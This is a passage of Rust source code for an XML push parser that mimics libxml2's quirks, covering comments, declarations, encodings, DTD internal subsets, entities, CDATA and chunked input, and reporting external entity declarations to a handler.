            }
            if matches!(self.at(at), b'<' | b'&') {
                return;
            }
            if !ascii_text(self.at(at)) {
                break;
            }
        }
        self.parse_char_data_complex(handlers);
    }

    /// The slower way of reading text, taken from the first byte that the quick
    /// scan does not know: goes on to the next `<` or `&`, in pieces of 300 bytes.
    fn parse_char_data_complex(&mut self, handlers: &mut Handlers) {
        let mut buf = Vec::new();
        let (c, len) = loop {
            let (c, len) = self.current_char();
            if c == u32::from(b'<') || c == u32::from(b'&') || !is_char(c) {
                break (c, len);
            }
            if c == u32::from(b']') && self.nxt(1) == b']' && self.nxt(2) == b'>' {
                self.fatal();
            }
            if c == 0xa {
                buf.push(b'\n');
            } else {
                buf.extend_from_slice(&self.input[self.cur..self.cur + len]);
            }
            self.cur += len;
            if buf.len() >= BIG_BUFFER_SIZE {
                handlers.on_characters(&buf);
                buf.clear();
            }
        };
        if !buf.is_empty() {
            handlers.on_characters(&buf);
        }
        if c != 0 && !is_char(c) {
            // a character that XML does not allow is skipped
            self.fatal();
            self.cur += len;
        }
    }

    /// `<!-- ... -->`. Two hyphens inside a comment are a mistake, and libxml2
    /// then skips both, so that `--->` does not end a comment. That only holds
    /// while the comment is plain ASCII: from the first other byte on, libxml2
    /// reads it character by character and any `-->` ends it.
    fn parse_comment(&mut self) {
        self.cur += 4;
        loop {
            let c = self.raw();
            if c == b'-' {
                if self.nxt(1) == b'-' {
                    if self.nxt(2) == b'>' {
                        self.cur += 3;
                        return;
                    }
                    self.fatal();
                    self.cur += 1;
                }
                self.cur += 1;
            } else if matches!(c, b'\n' | b'\t' | 0x20..=0x7f) || (c == b'\r' && self.nxt(1) == b'\n') {
                self.cur += 1;
            } else {
                break;
            }
        }
        // the two characters before the one that is looked at
        let mut before = [0; 2];
        let mut seen = 0;
        loop {
            let (c, len) = self.current_char();
            if !is_char(c) {
                // the end of the input, or a character that XML does not allow
                return self.fatal();
            }
            let hyphens = seen >= 2 && before == [u32::from(b'-'); 2];
            self.cur += len;
            if hyphens {
                if c == u32::from(b'>') {
                    return;
                }
                self.fatal();
            }
            before = [before[1], c];
            seen += 1;
        }
    }

    /// `<?target ...?>`. A second XML declaration is the one mistake that the
    /// original lets pass, because some SOAP clients send it.
    fn parse_pi(&mut self) {
        self.cur += 2;
        let Some(target) = self.parse_name(true) else {
            self.fatal();
            return;
        };
        if target.len() >= 3 && target[..3].eq_ignore_ascii_case(b"xml") {
            if target.len() == 3 {
                self.fatal_ignorable();
            } else if target != b"xml-stylesheet" && target != b"xml-model" {
                // only a warning, but it carries the same code
                self.last_error_ignorable = Some(true);
            }
        }
        if self.starts_with(b"?>") {
            self.cur += 2;
            return;
        }
        if self.skip_blanks() == 0 {
            self.fatal();
        }
        loop {
            let (c, len) = self.current_char();
            if !is_char(c) {
                // the end of the input, or a character that XML does not allow
                return self.fatal();
            }
            if c == u32::from(b'?') && self.nxt(1) == b'>' {
                self.cur += 2;
                return;
            }
            self.cur += len;
        }
    }

    /// `<?xml version=... encoding=... standalone=...?>` at the very start.
    fn parse_xml_decl(&mut self) {
        self.cur += 5;
        self.skip_blanks();
        let mut version = None;
        if self.starts_with(b"version") {
            self.cur += 7;
            if let Some(quote) = self.parse_decl_quote() {
                version = self.parse_version_num();
                self.close_decl_quote(quote);
            }
        }
        match version.as_deref() {
            Some(b"1.0") => {}
            // another 1.x only draws a warning
            Some(other) if other.starts_with(b"1.") => self.error(),
            _ => self.fatal(),
        }
        if !is_blank(self.raw()) {
            if self.starts_with(b"?>") {
                self.cur += 2;
                return;
            }
            self.fatal();
        }
        self.skip_blanks();
        let mut switched = false;
        if self.starts_with(b"encoding") {
            self.cur += 8;
            if let Some(quote) = self.parse_decl_quote() {
                let start = self.cur;
                if self.raw().is_ascii_alphabetic() {
                    while self.raw().is_ascii_alphanumeric() || matches!(self.raw(), b'.' | b'_' | b'-') {
                        self.cur += 1;
                    }
                } else {
                    self.fatal();
                }
                let name = self.input[start..self.cur].to_ascii_lowercase();
                if self.close_decl_quote(quote) && !name.is_empty() {
                    switched = self.switch_encoding(&name);
                    if self.instate == InState::Eof {
                        return;
                    }
                }
            }
        }
        if switched && !is_blank(self.raw()) {
            if self.starts_with(b"?>") {
                self.cur += 2;
                return;
            }
            self.fatal();
        }
        self.skip_blanks();
        if self.starts_with(b"standalone") {
            self.cur += 10;
            if let Some(quote) = self.parse_decl_quote() {
                if self.starts_with(b"no") {
                    self.cur += 2;
                } else if self.starts_with(b"yes") {
                    self.standalone = true;
                    self.cur += 3;
                } else {
                    self.fatal();
                }
                self.close_decl_quote(quote);
            }
        }
        self.skip_blanks();
        if self.starts_with(b"?>") {
            self.cur += 2;
        } else {
            self.fatal();
            // libxml2 looks for the `>` as in a C string, so a zero byte ends
            // the search too, and what follows that byte is read as the document
            while self.cur < self.input.len() && !matches!(self.raw(), b'>' | 0) {
                self.cur += 1;
            }
            if self.cur < self.input.len() {
                self.cur += 1;
            }
        }
    }

    /// `= "` after the name of a part of the XML declaration. Returns the quote.
    fn parse_decl_quote(&mut self) -> Option<u8> {
        self.skip_blanks();
        if self.raw() != b'=' {
            self.fatal();
            return None;
        }
        self.cur += 1;
        self.skip_blanks();
        let quote = self.raw();
        if quote != b'"' && quote != b'\'' {
            self.fatal();
            return None;
        }
        self.cur += 1;
        Some(quote)
    }

    fn close_decl_quote(&mut self, quote: u8) -> bool {
        if self.raw() == quote {
            self.cur += 1;
            return true;
        }
        self.fatal();
        false
    }

    /// A digit, a dot and digits.
    fn parse_version_num(&mut self) -> Option<Vec<u8>> {
        let start = self.cur;
        if !self.raw().is_ascii_digit() {
            return None;
        }
        self.cur += 1;
        if self.raw() != b'.' {
            return None;
        }
        self.cur += 1;
        while self.raw().is_ascii_digit() {
            self.cur += 1;
        }
        Some(self.input[start..self.cur].to_vec())
    }

    /// The encoding that the document declares, in lower case. True if what
    /// follows the declaration is read differently from here on.
    fn switch_encoding(&mut self, name: &[u8]) -> bool {
        let utf16 = matches!(self.encoding, Encoding::Utf16Le | Encoding::Utf16Be);
        match name {
            b"utf-8" | b"utf8" => false,
            b"utf-16" | b"utf16" => {
                if !utf16 {
                    // labelled UTF-16, but it could be read as UTF-8 up to here
                    self.fatal();
                }
                false
            }
            b"us-ascii" | b"ascii" => true,
            b"iso-8859-1" | b"iso_8859-1" | b"iso-latin-1" | b"latin1" | b"l1" | b"utf-16le" | b"utf-16be" => {
                if !utf16 && name[0] != b'u' {
                    self.reread_as(Encoding::Latin1);
                }
                true
            }
            _ => {
                // Names libxml2 does not know itself go to the converter library,
                // which compares them without their punctuation.
                let plain: Vec<u8> = name.iter().copied().filter(u8::is_ascii_alphanumeric).collect();
                match plain.as_slice() {
                    b"utf8" | b"usascii" | b"ascii" | b"iso646us" | b"ansix341968" | b"csascii" | b"cp367" | b"ibm367" => {}
                    b"iso88591" | b"isolatin1" | b"latin1" | b"l1" | b"cp819" | b"ibm819" | b"csisolatin1" | b"isoir100" if !utf16 => self.reread_as(Encoding::Latin1),
                    b"windows1252" | b"cp1252" if !utf16 => self.reread_as(Encoding::Windows1252),
                    // Encodings in which ASCII is not ASCII: these cannot be read here
                    _ if utf16 || hides_ascii(&plain) => {
                        self.fatal();
                        self.halt();
                        return false;
                    }
                    // Any other encoding keeps ASCII where it is, and the markup is
                    // all ASCII. Reading the rest byte for byte garbles foreign
                    // letters, which no check depends on, and keeps the document
                    // from being scanned as raw text, where every tag looks like
                    // an attack.
                    _ => self.reread_as(Encoding::Latin1),
                }
                true
            }
        }
    }

    /// What follows the declaration was taken for UTF-8 so far; it is read
    /// again in the encoding that the declaration names.
    fn reread_as(&mut self, encoding: Encoding) {
        let tail = self.input.split_off(self.cur);
        self.encoding = encoding;
        self.append(&tail);
    }

    /// A quoted literal: a system identifier, the value of an entity or, with
    /// `public`, a public identifier, which only a few characters may be in.
    fn parse_literal(&mut self, public: bool) -> Option<Vec<u8>> {
        let quote = self.raw();
        if quote != b'"' && quote != b'\'' {
            self.fatal();
            return None;
        }
        self.cur += 1;
        let start = self.cur;
        if public {
            while self.cur < self.input.len() && self.raw() != quote && is_pubid_char(self.raw()) {
                self.cur += 1;
            }
        } else {
            loop {
                let (c, len) = self.current_char();
                if !is_char(c) || self.raw() == quote {
                    break;
                }
                self.cur += len;
            }
        }
        let literal = self.input[start..self.cur].to_vec();
        if self.raw() == quote && self.cur < self.input.len() {
            self.cur += 1;
        } else {
            self.fatal();
        }
        Some(literal)
    }

    /// `SYSTEM "uri"` or `PUBLIC "id" "uri"`. Returns the system identifier and
    /// whether a public identifier was there. Only a notation may leave out the
    /// system identifier after a public one, which is what `strict` forbids.
    fn parse_external_id(&mut self, strict: bool) -> (Option<Vec<u8>>, bool) {
        if self.starts_with(b"SYSTEM") {
            self.cur += 6;
            if self.skip_blanks() == 0 {
                self.fatal();
            }
            (self.parse_literal(false), false)
        } else if self.starts_with(b"PUBLIC") {
            self.cur += 6;
            if self.skip_blanks() == 0 {
                self.fatal();
            }
            let public = self.parse_literal(true).is_some();
            if self.skip_blanks() == 0 {
                if !strict {
                    return (None, public);
                }
                self.fatal();
            }
            if !strict && self.raw() != b'"' && self.raw() != b'\'' {
                return (None, public);
            }
            (self.parse_literal(false), public)
        } else {
            (None, false)
        }
    }

    /// `<!DOCTYPE name ...`, up to the internal subset or the closing `>`.
    fn parse_doctype_decl(&mut self) {
        self.cur += 9;
        self.skip_blanks();
        if self.parse_name(true).is_none() {
            self.fatal();
        }
        self.skip_blanks();
        let (uri, public) = self.parse_external_id(true);
        if uri.is_some() || public {
            self.has_external_subset = true;
        }
        self.skip_blanks();
        if self.raw() == b'[' {
            return;
        }
        if self.raw() != b'>' {
            self.fatal();
        }
        if self.cur < self.input.len() {
            self.cur += 1;
        }
    }

    /// Whether the whole internal subset has arrived: its closing `]`, outside
    /// quotes and comments, followed by `>`.
    ///
    /// As in libxml2 the search goes on where the last one stopped, without
    /// remembering that it stopped inside a comment. A comment that arrives in
    /// two pieces therefore does not hide a `]>` in its second piece.
    fn internal_subset_complete(&mut self) -> bool {
        let buf = &self.input;
        let mut quote = 0;
        let mut base = self.cur + self.check_index;
        while base < buf.len() {
            let c = buf[base];
            if quote != 0 {
                if c == quote {
                    quote = 0;
                }
            } else if c == b'<' && buf[base..].starts_with(b"<!--") && base + 4 < buf.len() {
                match find(&buf[base..], b"-->") {
                    Some(end) => base += end + 2,
                    None => {
                        base = buf.len().saturating_sub(3).max(base);
                        break;
                    }
                }
            } else if c == b'"' || c == b'\'' {
                quote = c;
            } else if c == b']' {
                if base + 1 >= buf.len() {
                    break;
                }
                if buf[base + 1] == b']' {
                    base += 1;
                } else {
                    match buf[base + 1..].iter().find(|&&c| !is_blank(c)) {
                        Some(b'>') => {
                            self.check_index = 0;
                            return true;
                        }
                        Some(_) => {}
                        None => break,
                    }
                }
            }
            base += 1;
        }
        // an open quote makes the next search start over
        self.check_index = if quote == 0 { base - self.cur } else { 0 };
        false
    }

    fn parse_internal_subset(&mut self, handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        self.cur += 1;
        while self.raw() != b']' && self.instate != InState::Eof {
            let check = self.cur;
            self.skip_blanks();
            self.parse_markup_decl(handlers, receiver);
            if self.instate == InState::Eof {
                return;
            }
            self.parse_pe_reference();
            if self.cur == check {
                // something that is no declaration
                self.fatal();
                break;
            }
        }
        if self.raw() == b']' {
            self.cur += 1;
            self.skip_blanks();
        }
        if self.raw() != b'>' {
            self.fatal();
            return;
        }
        self.cur += 1;
    }

    fn parse_markup_decl(&mut self, handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        if self.starts_with(b"<!ENTITY") {
            self.parse_entity_decl(handlers, receiver);
        } else if self.starts_with(b"<!ATTLIST") {
            self.parse_attribute_list_decl();
        } else if self.starts_with(b"<!--") {
            self.parse_comment();
        } else if self.starts_with(b"<?") {
            self.parse_pi();
        } else if self.starts_with(b"<!ELEMENT") {
            self.parse_element_decl();
        } else if self.starts_with(b"<!NOTATION") {
            self.parse_notation_decl();
        }
    }

    /// `<!NOTATION name SYSTEM "uri">` or `<!NOTATION name PUBLIC "id">`.
    /// Nothing in it is reported, but a mistake in it breaks the document.
    fn parse_notation_decl(&mut self) {
        self.cur += 10;
        if self.skip_blanks() == 0 || self.parse_name(true).is_none() || self.skip_blanks() == 0 {
            self.fatal();
            return;
        }
        self.parse_external_id(false);
        self.skip_blanks();
        if self.raw() == b'>' {
            self.cur += 1;
        } else {
            self.fatal();
        }
    }

    /// `<!ELEMENT name content>`. Nothing in it is reported, but a mistake in
    /// it breaks the document, and what follows it is then read from where the
    /// mistake was found.
    fn parse_element_decl(&mut self) {
        self.cur += 9;
        if self.skip_blanks() == 0 {
            self.fatal();
            return;
        }
        if self.parse_name(true).is_none() {
            self.fatal();
            return;
        }
        if self.skip_blanks() == 0 {
            self.fatal();
        }
        if self.starts_with(b"EMPTY") {
            self.cur += 5;
        } else if self.starts_with(b"ANY") {
            self.cur += 3;
        } else if self.raw() == b'(' {
            self.cur += 1;
            self.skip_blanks();
            if self.starts_with(b"#PCDATA") {
                self.parse_mixed_content();
            } else {
                self.parse_children_content(1);
            }
        } else {
            self.fatal();
            return;
        }
        self.skip_blanks();
        if self.raw() == b'>' {
            self.cur += 1;
        } else {
            self.fatal();
        }
    }

    /// `#PCDATA)` or `#PCDATA | name | name)*`, after the opening parenthesis.
    fn parse_mixed_content(&mut self) {
        self.cur += 7;
        self.skip_blanks();
        if self.raw() == b')' {
            self.cur += 1;
            if self.raw() == b'*' {
                self.cur += 1;
            }
            return;
        }
        while self.raw() == b'|' {
            self.cur += 1;
            self.skip_blanks();
            if self.parse_name(true).is_none() {
                return self.fatal();
            }
            self.skip_blanks();
        }
        if self.raw() == b')' && self.nxt(1) == b'*' {
            self.cur += 2;
        } else {
            self.fatal();
        }
    }

    /// A name or a group in parentheses, and how often it may occur.
    fn parse_content_particle(&mut self, depth: usize) -> bool {
        if self.raw() == b'(' {
            self.cur += 1;
            self.skip_blanks();
            return self.parse_children_content(depth + 1);
        }
        if self.parse_name(true).is_none() {
            self.fatal();
            return false;
        }
        if matches!(self.raw(), b'?' | b'*' | b'+') {
            self.cur += 1;
        }
        true
    }

    /// `a, b, c)` or `a | b | c)`, after the opening parenthesis: a group of
    /// names and groups, all separated the same way. False if it is not one.
    fn parse_children_content(&mut self, depth: usize) -> bool {
        // libxml2 gives up on groups nested deeper than this
        if depth > 128 {
            self.fatal();
            return false;
        }
        self.skip_blanks();
        if !self.parse_content_particle(depth) {
            return false;
        }
        self.skip_blanks();
        let mut separator = 0;
        while self.raw() != b')' {
            let c = self.raw();
            if !matches!(c, b',' | b'|') || (separator != 0 && separator != c) {
                self.fatal();
                return false;
            }
            separator = c;
            self.cur += 1;
            self.skip_blanks();
            if !self.parse_content_particle(depth) {
                return false;
            }
            self.skip_blanks();
        }
        self.cur += 1;
        if matches!(self.raw(), b'?' | b'*' | b'+') {
            self.cur += 1;
        }
        true
    }

    /// `%name;` between declarations. Parameter entities are never looked up.
    fn parse_pe_reference(&mut self) {
        if self.raw() != b'%' {
            return;
        }
        self.cur += 1;
        if self.parse_name(true).is_none() || self.raw() != b';' {
            self.fatal();
            return;
        }
        self.cur += 1;
        if self.standalone || (!self.has_external_subset && !self.has_pe_refs) {
            self.fatal_ignorable();
        } else {
            self.error();
        }
        self.has_pe_refs = true;
    }

    /// `<!ENTITY name "value">`, `<!ENTITY name SYSTEM "uri">` and their
    /// parameter entity forms. This is where an external entity shows itself.
    fn parse_entity_decl(&mut self, handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        self.cur += 8;
        if self.skip_blanks() == 0 {
            self.fatal();
        }
        let is_parameter = self.raw() == b'%';
        if is_parameter {
            self.cur += 1;
            if self.skip_blanks() == 0 {
                self.fatal();
            }
        }
        if self.parse_name(true).is_none() {
            self.fatal();
            return;
        }
        if self.skip_blanks() == 0 {
            self.fatal();
        }
        if self.raw() == b'"' || self.raw() == b'\'' {
            // an internal entity: its value is given here
            if let Some(value) = self.parse_literal(false) {
                self.check_entity_value(&value);
            }
        } else {
            let (uri, public) = self.parse_external_id(true);
            if uri.is_none() && !public {
                self.fatal();
            }
            if let Some(uri) = uri {
                // A system identifier has to be a URI and may not have a
                // fragment. One that is no URI is only noted, but the original
                // then never hears of a parameter entity declared with it.
                let reportable = match Uri::parse(&uri) {
                    None => {
                        self.error();
                        false
                    }
                    Some(parts) => {
                        if parts.has_fragment {
                            self.fatal();
                        }
                        !parts.has_fragment
                    }
                };
                if is_parameter {
                    if reportable {
                        handlers.on_external_entity(receiver);
                    }
                } else {
                    if self.raw() != b'>' && self.skip_blanks() == 0 {
                        self.fatal();
                    }
                    if self.starts_with(b"NDATA") {
                        // an unparsed entity goes to a callback the original does not set
                        self.cur += 5;
                        if self.skip_blanks() == 0 {
                            self.fatal();
                        }
                        self.parse_name(true);
                    } else {
                        handlers.on_external_entity(receiver);
                    }
                }
            }
        }
        self.skip_blanks();
        if self.raw() == b'>' {
            self.cur += 1;
        } else {
            self.fatal();
            self.halt();
        }
    }

    /// In the value of an entity, `%` and `&` may only start references, a
    /// parameter entity reference is not allowed in the internal subset at all,
    /// and a character reference has to name a character.
    fn check_entity_value(&mut self, value: &[u8]) {
        let mut at = 0;
        while at < value.len() {
            let c = value[at];
            at += 1;
            if c == b'%' || (c == b'&' && value.get(at) != Some(&b'#')) {
                let start = at;
                while at < value.len() && is_name_char(value[at], true) {
                    at += 1;
                }
                let named = at > start && is_name_start(value[start], true);
                if !named || value.get(at) != Some(&b';') || c == b'%' {
                    self.fatal();
                    return;
                }
            }
        }
        let mut at = 0;
        while let Some(start) = find(&value[at..], b"&#") {
            at += start + 2;
            let radix = if value.get(at) == Some(&b'x') { 16 } else { 10 };
            at += usize::from(radix == 16);
            let mut code: u32 = 0;
            while let Some(digit) = value.get(at).and_then(|&c| char::from(c).to_digit(radix)) {
                code = (code * radix + digit).min(0x110000);
                at += 1;
            }
            if value.get(at) != Some(&b';') || code >= 0x110000 || !is_char(code) {
                self.fatal();
                return;
            }
        }
    }

    /// `<!ATTLIST element attribute type default ...>`: keeps the default values,
    /// which are added to elements that do not carry the attribute, and which
    /// attributes are of a type whose values are cleared of surplus blanks.
    fn parse_attribute_list_decl(&mut self) {
        self.cur += 9;
        if self.skip_blanks() == 0 {
            self.fatal();
        }
        let Some(element) = self.parse_name(true) else {
            self.fatal();
            return;
        };
        self.skip_blanks();
        while self.raw() != b'>' && self.cur < self.input.len() {
            let Some(attribute) = self.parse_name(true) else {
                self.fatal();
                break;
            };
            if self.skip_blanks() == 0 {
                self.fatal();
                break;
            }
            let Some(cdata) = self.parse_attribute_type() else {
                self.fatal();
                break;
            };
            if self.skip_blanks() == 0 {
                self.fatal();
                break;
            }
            let mut default = None;
            if self.starts_with(b"#REQUIRED") {
                self.cur += 9;
            } else if self.starts_with(b"#IMPLIED") {
                self.cur += 8;
            } else {
                if self.starts_with(b"#FIXED") {
                    self.cur += 6;
                    if self.skip_blanks() == 0 {
                        self.fatal();
                    }
                }
                let Some(mut value) = self.parse_att_value(false) else { break };
                if !cdata {
                    value = value.split(|&c| c == b' ').filter(|word| !word.is_empty()).collect::<Vec<_>>().join(&b' ');
                }
                default = Some(value);
            }
            if self.raw() != b'>' && self.skip_blanks() == 0 {
                self.fatal();
                break;
            }
            // the first declaration of an attribute is the one that counts
            let key = (element.clone(), attribute.clone());
            if !self.declared.contains_key(&key) {
                if let Some(value) = default {
                    self.defaults.entry(element.clone()).or_default().push((attribute, value));
                }
                self.declared.insert(key, cdata);
            }
        }
        if self.raw() == b'>' {
            self.cur += 1;
        }
    }

    /// The type of a declared attribute. `Some(true)` for CDATA.
    fn parse_attribute_type(&mut self) -> Option<bool> {
        // longer names first, where one starts with another
        for name in [&b"CDATA"[..], b"IDREFS", b"IDREF", b"ID", b"ENTITY", b"ENTITIES", b"NMTOKENS", b"NMTOKEN"] {
            if self.starts_with(name) {
                self.cur += name.len();
                return Some(name == b"CDATA");
            }
        }
        if self.starts_with(b"NOTATION") {
            self.cur += 8;
            if self.skip_blanks() == 0 {
                return None;
            }
        }
        // an enumeration: ( a | b | c )
        if self.raw() != b'(' {
            return None;
        }
        let end = self.rest().iter().position(|&c| c == b')' || c == b'>')?;
        if self.at(self.cur + end) != b')' {
            return None;
        }
        self.cur += end + 1;
        Some(false)
    }

    /// Where the last `<` that arrived is, and the `>` that libxml2 takes for
    /// the end of the last complete tag: the first one after that `<` outside
    /// quotes or, if the tag it starts is not complete, the last one before it.
    /// A tag is read once it lies before that `>`, a text once it lies before
    /// that `<`.
    fn lasts(&self) -> (Option<usize>, Option<usize>) {
        let Some(last_lt) = self.rest().iter().rposition(|&c| c == b'<').map(|offset| self.cur + offset) else {
            return (None, None);
        };
        let mut at = last_lt + 1;
        while at < self.input.len() && self.input[at] != b'>' {
            let c = self.input[at];
            at += 1;
            if c == b'"' || c == b'\'' {
                while at < self.input.len() && self.input[at] != c {
                    at += 1;
                }
                if at < self.input.len() {
                    at += 1;
                }
            }
        }
        if at < self.input.len() {
            return (Some(last_lt), Some(at));
        }
        let before = self.input[self.cur..last_lt].iter().rposition(|&c| c == b'>').map(|offset| self.cur + offset);
        (Some(last_lt), before)
    }

    /// Checks the next `len` bytes of a CDATA section: `Ok` with how many of
    /// them are whole, allowed characters, or `Err` with where the first byte
    /// is that is none. A character cut off at the end is an error only when
    /// the section is `complete`.
    fn check_cdata(&self, len: usize, complete: bool) -> Result<usize, usize> {
        let text = &self.input[self.cur..self.cur + len];
        let mut at = 0;
        while at < len {
            let c = text[at];
            let size = match c {
                0x9 | 0xa | 0xd | 0x20..=0x7f => 1,
                0xc0..=0xdf => 2,
                0xe0..=0xef => 3,
                0xf0..=0xf7 => 4,
                _ => return Err(at),
            };
            if at + size > len {
                return if complete { Err(at) } else { Ok(at) };
            }
            if size > 1 {
                let mut code = u32::from(c) & (0xff >> (size + 1));
                for &next in &text[at + 1..at + size] {
                    if next & 0xc0 != 0x80 {
                        return Err(at);
                    }
                    code = (code << 6) | u32::from(next & 0x3f);
                }
                if !is_char(code) {
                    return Err(at);
                }
            }
            at += size;
        }
        Ok(at)
    }

    /// Reads as much of the input as is complete; all of it once `terminate` is set.
    fn try_or_finish(&mut self, terminate: bool, handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        let (mut last_lt, mut last_gt) = self.lasts();
        while self.instate != InState::Eof && self.avail() >= 1 {
            match self.instate {
                InState::Eof => {}
                InState::Start => {
                    if self.avail() < 2 {
                        return;
                    }
                    if self.starts_with(b"<?") {
                        if self.avail() < 5 || (!terminate && find(self.rest(), b"?>").is_none()) {
                            return;
                        }
                        if self.starts_with(b"<?xml") && is_blank(self.nxt(5)) {
                            self.parse_xml_decl();
                            if self.instate == InState::Eof {
                                return;
                            }
                        }
                    }
                    self.instate = InState::Misc;
                }
                InState::Misc | InState::Prolog | InState::Epilog => {
                    self.skip_blanks();
                    if self.avail() < 2 {
                        return;
                    }
                    if self.starts_with(b"<?") {
                        if !terminate && find(self.rest(), b"?>").is_none() {
                            self.waiting = Waiting::Pi;
                            return;
                        }
                        self.parse_pi();
                        self.waiting = Waiting::Nothing;
                    } else if self.starts_with(b"<!--") {
                        if !terminate && find(self.rest(), b"-->").is_none() {
                            self.waiting = Waiting::Comment;
                            return;
                        }
                        self.parse_comment();
                        self.waiting = Waiting::Nothing;
                    } else if self.instate == InState::Misc && self.starts_with(b"<!DOCTYPE") {
                        if !terminate && !self.rest().contains(&b'>') {
                            self.waiting = Waiting::Doctype;
                            return;
                        }
                        self.waiting = Waiting::Nothing;
                        self.parse_doctype_decl();
                        self.instate = if self.raw() == b'[' { InState::Dtd } else { InState::Prolog };
                    } else if self.starts_with(b"<!") && self.avail() < if self.instate == InState::Misc { 9 } else { 4 } {
                        return;
                    } else if self.instate == InState::Epilog {
                        // something after the root element
                        self.fatal();
                        self.halt();
                    } else {
                        self.instate = InState::StartTag;
                        (last_lt, last_gt) = self.lasts();
                    }
                }
                InState::Dtd => {
                    if !self.internal_subset_complete() {
                        return;
                    }
                    self.parse_internal_subset(handlers, receiver);
                    if self.instate == InState::Eof {
                        return;
                    }
                    // types that leave values alone need no further attention
                    self.normalized = self.declared.iter().filter(|(_, &cdata)| !cdata).map(|(key, _)| key.clone()).collect();
                    self.instate = InState::Prolog;
                }
                InState::StartTag => {
                    if self.avail() < 2 {
                        return;
                    }
                    if self.raw() != b'<' {
                        // text where an element has to start
                        self.fatal();
                        self.halt();
                        return;
                    }
                    if !terminate && last_gt.is_none_or(|gt| self.cur >= gt) {
                        return;
                    }
                    let Some(name) = self.parse_start_tag(handlers, receiver) else {
                        self.halt();
                        return;
                    };
                    self.waiting = Waiting::Nothing;
                    if self.starts_with(b"/>") {
                        self.cur += 2;
                        handlers.on_end_element(receiver);
                        self.pop_namespaces();
                        self.instate = if self.names.is_empty() { InState::Epilog } else { InState::Content };
                    } else {
                        if self.raw() == b'>' {
                            self.cur += 1;
                        } else {
                            // the tag was not closed; what follows is read as its content
                            self.fatal();
                        }
                        self.names.push(name);
                        self.instate = InState::Content;
                    }
                }
                InState::Content => {
                    if self.avail() < 2 {
                        return;
                    }
                    let before = self.cur;
                    let (c, next) = (self.raw(), self.nxt(1));
                    if c == b'<' && next == b'/' {
                        self.instate = InState::EndTag;
                        continue;
                    } else if c == b'<' && next == b'?' {
                        if !terminate && find(self.rest(), b"?>").is_none() {
                            self.waiting = Waiting::Pi;
                            return;
                        }
                        self.parse_pi();
                        self.waiting = Waiting::Nothing;
                    } else if c == b'<' && next != b'!' {
                        self.instate = InState::StartTag;
                        continue;
                    } else if self.starts_with(b"<!--") {
                        if !terminate && find(&self.rest()[4..], b"-->").is_none() {
                            self.waiting = Waiting::Comment;
                            return;
                        }
                        self.parse_comment();
                        self.waiting = Waiting::Nothing;
                    } else if self.starts_with(b"<![CDATA[") {
                        self.cur += 9;
                        self.instate = InState::CdataSection;
                        continue;
                    } else if c == b'<' && self.avail() < 9 {
                        return;
                    } else if c == b'&' {
                        if !terminate && !self.rest().contains(&b';') {
                            return;
                        }
                        self.parse_reference(handlers);
                    } else if c != b'<' {
                        // a short text waits for the tag that ends it, so that
                        // it is not cut at the end of a piece of input
                        if self.avail() < BIG_BUFFER_SIZE && !terminate && last_lt.is_none_or(|lt| self.cur > lt) {
                            return;
                        }
                        self.parse_char_data(handlers);
                    }
                    if self.cur == before {
                        // nothing that content can be
                        self.fatal();
                        self.halt();
                    }
                }
                InState::EndTag => {
                    if self.avail() < 2 || (!terminate && last_gt.is_none_or(|gt| self.cur >= gt)) {
                        return;
                    }
                    self.parse_end_tag(handlers, receiver);
                    self.names.pop();
                    self.pop_namespaces();
                    self.instate = if self.names.is_empty() { InState::Epilog } else { InState::Content };
                }
                InState::CdataSection => {
                    let end = find(self.rest(), b"]]>");
                    if end.is_none() && self.avail() < BIG_BUFFER_SIZE + 2 {
                        return;
                    }
                    // a long section is handed on in pieces, cut between characters
                    let checked = self.check_cdata(end.unwrap_or(BIG_BUFFER_SIZE), end.is_some());
                    let Ok(len) = checked else {
                        // Not UTF-8, or a character XML does not allow. Nothing
                        // more is read of this piece of input, and the next
                        // piece is read from the offending byte.
                        self.cur += checked.unwrap_or_else(|bad| bad);
                        self.fatal();
                        return;
                    };
                    handlers.on_characters(&self.input[self.cur..self.cur + len]);
                    match end {
                        Some(end) => {
                            self.cur += end + 3;
                            self.instate = InState::Content;
                        }
                        None => {
                            self.cur += len;
                            return;
                        }
                    }
                }
            }
        }
    }

    /// Takes the next piece of the document. True when the document is known
    /// not to be well formed and the last problem found is not one of the two
    /// that the original overlooks.
    fn parse_chunk(&mut self, chunk: &[u8], terminate: bool, handlers: &mut Handlers, receiver: &mut dyn Receiver) -> bool {
        let rejected = |sax: &Self| sax.last_error_ignorable == Some(false);
        if self.instate == InState::Eof {
            return rejected(self);
        }
        // a CR at the end may be half of a CR LF: it waits for the next piece
        let ends_in_cr = !terminate && chunk.last() == Some(&b'\r');
        let before = self.input.len();
        self.append(&chunk[..chunk.len() - usize::from(ends_in_cr)]);
        // While libxml2 waits for the end of a tag, a comment, a processing
        // instruction, a CDATA section or a document type declaration, it only
        // looks again once a `>` came in. That decides how much has arrived by
        // the time a broken tag is read, and where a long CDATA section is cut.
        let needs_gt = matches!(self.instate, InState::StartTag | InState::EndTag | InState::CdataSection | InState::Dtd) || self.waiting != Waiting::Nothing;
        // A piece that is nothing but the CR that is held back counts as no
        // piece at all, and libxml2 then looks regardless.
        let only_cr = ends_in_cr && chunk.len() == 1;
        if terminate || !needs_gt || only_cr || self.input[before..].contains(&b'>') {
            self.try_or_finish(terminate, handlers, receiver);
        }
        if self.instate == InState::Eof {
            return rejected(self);
        }
        self.input.drain(..self.cur);
        self.cur = 0;
        if ends_in_cr {
            self.append(b"\r");
        }
        if terminate {
            // the root element has to be closed, and nothing may be left over
            if self.instate != InState::Epilog || self.avail() > 0 {
                self.fatal();
            }
            self.instate = InState::Eof;
        }
        !self.well_formed && rejected(self)
    }
}

#[derive(PartialEq)]
enum State {
    Start,
    AccumulateFirstBytes,
    StartParsing,
    Parsing,
    Error,
}

/// The XML parser.
pub struct ParserXml {
    state: State,
    /// The first bytes, kept until there are enough to start on.
    buf: Vec<u8>,
    sax: Option<Sax>,
    handlers: Handlers,
}

impl ParserXml {
    pub fn new(parser_depth: usize) -> Self {
        let mut key = KeyStack::new();
        // never reported: only what follows the first subkey is
        key.push(b"xml");
        Self {
            state: State::Start,
            buf: Vec::new(),
            sax: None,
            handlers: Handlers { receiver: Buffered::new(parser_depth), key, elem_track_stack: Vec::new(), failed: false, parser_depth },
        }
    }
}

impl Parser for ParserXml {
    /// An empty `data` means the end of the input, as for `finish`.
    ///
